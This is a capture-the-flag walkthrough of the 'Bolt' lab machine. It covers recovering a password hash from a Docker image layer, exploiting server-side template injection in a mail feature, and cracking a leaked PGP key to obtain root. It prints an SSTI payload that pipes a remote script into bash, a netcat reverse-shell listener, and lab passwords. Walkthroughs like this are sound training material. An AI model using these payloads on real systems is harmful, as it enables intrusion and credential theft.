# Bolt

**Difficulty:** Medium | **OS:** Linux | **IP:** `10.129.93.160`

## Summary
**Bolt** is a medium-difficulty Linux machine that highlights risks associated with exposed container artifacts, Server-Side Template Injection (SSTI) in web applications, improper storage of sensitive keys in local application data, and weak passphrase protection on cryptographic keys. Initial access is achieved by inspecting an extracted Docker image layer archive to recover a SQLite database containing an administrator password hash, cracking the hash to access administrative portals, using a leaked invitation code on a related subdomain, and exploiting an SSTI vulnerability in a mail-sending feature to execute arbitrary system commands. Lateral movement to user `eddie` and privilege escalation to `root` are completed by locating a leaked PGP private key in browser extension logs, cracking its passphrase, and decrypting a stored secret containing the `root` credentials.

## Reconnaissance

### Port Scanning (Nmap)
We begin by enumerating active TCP ports and identifying service versions:

- **22**: SSH (OpenSSH 8.2p1 (Ubuntu 4ubuntu0.3))
- **80**: HTTP (nginx 1.18.0)
- **443**: HTTPS (nginx/1.18.0 (SSL/TLS))

### Web, Subdomain & Artifact Enumeration
1) Enumerating the web application and virtual hosts identifies multiple subdomains associated with the domain (`bolt.htb`), including `passbolt`, `demo`, and `mail`.
2) Inspecting an available Docker image archive and examining its filesystem layers (`layer.tar`) uncovers a SQLite database (`db.sqlite3`):

```
for file in $(tree -fas | grep "layer.tar" | awk 'NF{print $NF}'); do echo -e "Listando $file"; 7z l $file; done
```

3) Querying the extracted SQLite database exposes user account records and an MD5-crypt password hash for the `admin` account (`$1$sm1RceCh$rSd3PygnS/6jlFDfF2J5q.`), which cracks to `deadbolt`.
4) Reviewing available files and application configurations reveals an invitation code (`XNSS-HSJW-3NGU-8XTJ`) used to register an account on the demo/mail portal.

## Exploitation (Initial Access)

### Server-Side Template Injection (SSTI) via Mailer
After registering and logging into the web mail interface, sending a message to oneself allows testing whether template expressions are evaluated server-side.

- **Vulnerability Mechanism:** Submitting template syntax such as `{{4*4}}` in the message body causes the backend template engine to evaluate the expression (`16`) before delivering or rendering the message, confirming an SSTI flaw.
- **Execution**:
  1) Injecting a Python object traversal payload that accesses the os module via `__builtins__.__import__` allows executing system commands:

```
{{ self.__init__.__globals__.__builtins__.__import__('os').popen("curl http://10.10.14.28/|bash").read() }}
```

  2) Hosting a reverse shell script on an HTTP server and starting a listener (`nc -nlvp 443`) triggers outbound execution when the payload runs.
  3) Catching the incoming connection establishes an interactive shell session under the service user context, allowing retrieval of `user.txt`.

## Lateral Movement (eddie) & Privilege Escalation (root)

### Database & Local Account Access
Enumerating system files and configuration data reveals database credentials (`passbolt` : `rT2;jW7<eY8!dX8}pQ8%`), PGP public keys for users (`eddie`, `clark`), and an encrypted PGP message block containing secrets. Testing the recovered password against user `eddie` grants shell access under that account.

### PGP Private Key Recovery & Decryption
1) Running local enumeration under user `eddie` uncovers a leaked PGP private key block stored inside browser extension data:

```
Path: /home/eddie/.config/google-chrome/Default/Local Extension Settings/didegimhafipceonhjepacocaffmoppf/00003.log
```

2) Extracting the PGP private key block to a file (`eddie.private.key`) and converting it to a crackable hash format using `gpg2john`:

```
gpg2john eddie.private.key > hash
```

3) Cracking the key's passphrase recovers `merrychristmas`.
4) Importing the private key with gpg `--import eddie.private.key` and decrypting the saved PGP secret message reveals the `root` account password:

   **Root Password:** `Z(2rmxsNW(Z?3=p/9s`

5) Authenticating as `root` (`su root`) using the decrypted password provides full administrative control over the host and access to `root.txt`.
